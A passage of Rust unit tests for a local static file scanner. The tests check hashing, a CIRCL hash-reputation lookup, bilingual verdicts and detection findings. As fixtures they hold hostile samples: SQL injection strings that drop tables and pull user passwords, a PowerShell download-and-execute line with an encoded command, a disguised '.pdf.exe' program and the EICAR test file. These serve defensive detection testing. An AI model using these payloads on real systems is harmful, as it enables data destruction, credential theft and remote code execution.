        assert!(refused.contains("un seul fichier"), "{refused}");
        std::env::set_var("MULTITOOL_HASHLOOKUP_URL", &base);
        let result = FileScanner.run(&Input::new().with("path", file.to_string_lossy().to_string()).with("reputation", true));
        std::env::remove_var("MULTITOOL_HASHLOOKUP_URL");
        let out = result.unwrap();
        let request = server.join().unwrap();
        assert!(request.starts_with("GET /lookup/sha256/ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad "), "{request}");
        assert!(!request.contains("secret-interne"), "le nom du fichier ne doit pas partir");
        let get = |k: &str| out.table.iter().find(|e| e.label == k).map(|e| e.value.clone()).unwrap_or_default();
        assert_eq!(get("Réputation (CIRCL hashlookup)"), "connu (NSRL)");
        assert!(get("Verdict").starts_with("Aucun signe"), "un fichier connu ne change pas le verdict : {}", get("Verdict"));
        assert!(out.grid.as_ref().is_some_and(|g| g.rows.iter().any(|r| r.iter().any(|c| c.contains("Fichier connu (CIRCL hashlookup)")))) || out.text.contains("Fichier connu (CIRCL hashlookup)"), "constat absent");
        // Sans la case, aucune ligne de réputation.
        let plain = FileScanner.run(&Input::new().with("path", file.to_string_lossy().to_string())).unwrap();
        assert!(!plain.table.iter().any(|e| e.label.starts_with("Réputation")));
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn running_on_real_files_hashes_and_reports_without_executing() {
        let dir = std::env::temp_dir().join(format!("mt-scan-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("compte-rendu.txt");
        std::fs::File::create(&file).unwrap().write_all(b"abc").unwrap();
        let out = FileScanner.run(&Input::new().with("path", file.to_string_lossy().to_string())).unwrap();
        let get = |k: &str| out.table.iter().find(|e| e.label == k).map(|e| e.value.clone()).unwrap_or_default();
        assert_eq!(get("SHA-256"), "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad");
        assert_eq!(get("MD5"), "900150983cd24fb0d6963f7d28e17f72");
        assert!(get("Verdict").starts_with("Aucun signe"));
        assert!(out.text.contains("ne peut donc pas prouver"));
        assert!(FileScanner.run(&Input::new().with("path", "")).is_err());
        assert!(FileScanner.run(&Input::new().with("path", dir.to_string_lossy().to_string())).is_err());
        assert!(FileScanner.run(&Input::new().with("path", dir.join("absent").to_string_lossy().to_string())).is_err());
        std::fs::remove_dir_all(&dir).ok();
    }


    #[test]
    fn the_english_report_has_english_labels_findings_and_verdicts() {
        use multitool_core::{with_lang, Lang};
        with_lang(Lang::En, || {
            let dir = std::env::temp_dir().join(format!("mt-scan-en-{}", std::process::id()));
            std::fs::create_dir_all(&dir).unwrap();
            let file = dir.join("requests.txt");
            std::fs::write(&file, b"username=admin' OR '1'='1'--&password=x\nid=1 UNION SELECT login, pass FROM users\n'; DROP TABLE users;--\n").unwrap();
            let out = FileScanner.run(&Input::new().with("path", file.to_string_lossy().to_string())).unwrap();
            let get = |k: &str| out.table.iter().find(|e| e.label == k).map(|e| e.value.clone()).unwrap_or_default();
            assert!(get("Verdict").starts_with("SUSPICIOUS"), "{}", get("Verdict"));
            assert!(get("Risk score").contains("point(s) to examine"), "{}", get("Risk score"));
            assert_eq!(get("Real type"), "Text");
            assert!(get("Size").contains("B (") && !get("Size").contains(" o "), "{}", get("Size"));
            assert!(!get("Entropy").is_empty() && !get("SHA-256").is_empty());
            let grid = out.grid.as_ref().expect("table of findings");
            assert_eq!(grid.columns, ["Severity", "Check", "Finding", "What to do"]);
            let all: Vec<String> = grid.rows.iter().map(|r| r.join(" | ")).collect();
            assert!(all.iter().any(|r| r.starts_with("High | SQL injection: data destruction")), "{all:?}");
            assert!(all.iter().any(|r| r.contains("Several SQL injection techniques together")), "{all:?}");
            assert!(out.text.contains("local and static") && out.text.contains("virustotal.com"), "{}", out.text);
            // Dossier : libellés et colonnes anglais.
            let folder = FileScanner.run(&Input::new().with("folder", dir.to_string_lossy().to_string())).unwrap();
            let labels: Vec<&str> = folder.table.iter().map(|e| e.label.as_str()).collect();
            for expected in ["Folder", "Scan", "Files analysed", "Very suspicious", "Suspicious", "To check", "No sign of concern", "Most worrying file"] {
                assert!(labels.contains(&expected), "{expected} absent de {labels:?}");
            }
            assert_eq!(folder.grid.as_ref().unwrap().columns, ["Verdict", "Score", "File", "Type", "Size", "Main finding", "SHA-256"]);
            // Un fichier sans histoire : le verdict commence par « No sign » (contrat avec le tableau de bord).
            let note = dir.join("notes.txt");
            std::fs::write(&note, b"Shopping list: bread, milk, eggs.\n").unwrap();
            let clean = FileScanner.run(&Input::new().with("path", note.to_string_lossy().to_string())).unwrap();
            let verdict = clean.table.iter().find(|e| e.label == "Verdict").map(|e| e.value.clone()).unwrap_or_default();
            assert!(verdict.starts_with("No sign"), "{verdict}");
            assert!(!verdict.to_lowercase().contains("safe"), "{verdict}");
            std::fs::remove_dir_all(&dir).ok();
        });
    }

    #[test]
    fn the_english_analysis_names_scripts_documents_and_programs_in_english() {
        use multitool_core::{with_lang, Lang};
        with_lang(Lang::En, || {
            let script = b"powershell -enc AAAA\niex (new-object net.webclient).downloadstring('http://x')\n";
            let a = analyze("setup.ps1", script, script.len() as u64);
            assert_eq!(has(&a, "Downloads then runs"), Some(Level::Critical), "{:?}", titles(&a));
            assert_eq!(has(&a, "PowerShell: encoded command"), Some(Level::High), "{:?}", titles(&a));
            let (score, verdict) = run_on(&a);
            assert!(score >= 60 && verdict.starts_with("VERY SUSPICIOUS"), "{score} {verdict}");
            // Programme déguisé : constats de nom et de type en anglais.
            let pe = binary::testing::build_pe(vec![binary::testing::Section { name: ".text", data: vec![1; 1024], virtual_size: 0, flags: binary::testing::CODE }], 0x1000, &["ExitProcess"]);
            let a = analyze("invoice.pdf.exe", &pe, pe.len() as u64);
            assert_eq!(has(&a, "Double extension"), Some(Level::Critical), "{:?}", titles(&a));
            let a = analyze("photo.jpg", &pe, pe.len() as u64);
            assert!(a.findings.iter().any(|f| f.level == Level::Critical && f.title.starts_with("Program disguised as")), "{:?}", titles(&a));
            assert!(titles(&a).iter().any(|t| t == "Program type"), "{:?}", titles(&a));
            // Gravités.
            assert_eq!(Level::Critical.label(), "Critical");
            assert_eq!(Level::Info.label(), "Information");
            // Aucune lettre accentuée ne doit rester dans les constats anglais.
            let accents = "àâäçéèêëîïôöùûüÿœ";
            for f in &a.findings {
                let text = format!("{} {} {}", f.title, f.detail, f.advice);
                assert!(!text.chars().any(|c| accents.contains(c)), "texte français restant : {text}");
            }
        });
    }

    #[test]
    fn the_english_eicar_finding_is_explained_in_english() {
        use multitool_core::{with_lang, Lang};
        with_lang(Lang::En, || {
            let bytes = eicar();
            let a = analyze("test.com", &bytes, bytes.len() as u64);
            let f = a.findings.iter().find(|f| f.level == Level::Critical).expect("eicar");
            assert!(f.title.starts_with("Antivirus test file"), "{}", f.title);
            assert!(f.detail.contains("harmless"), "{}", f.detail);
            assert!(run_on(&a).1.starts_with("VERY SUSPICIOUS"));
        });
    }
}
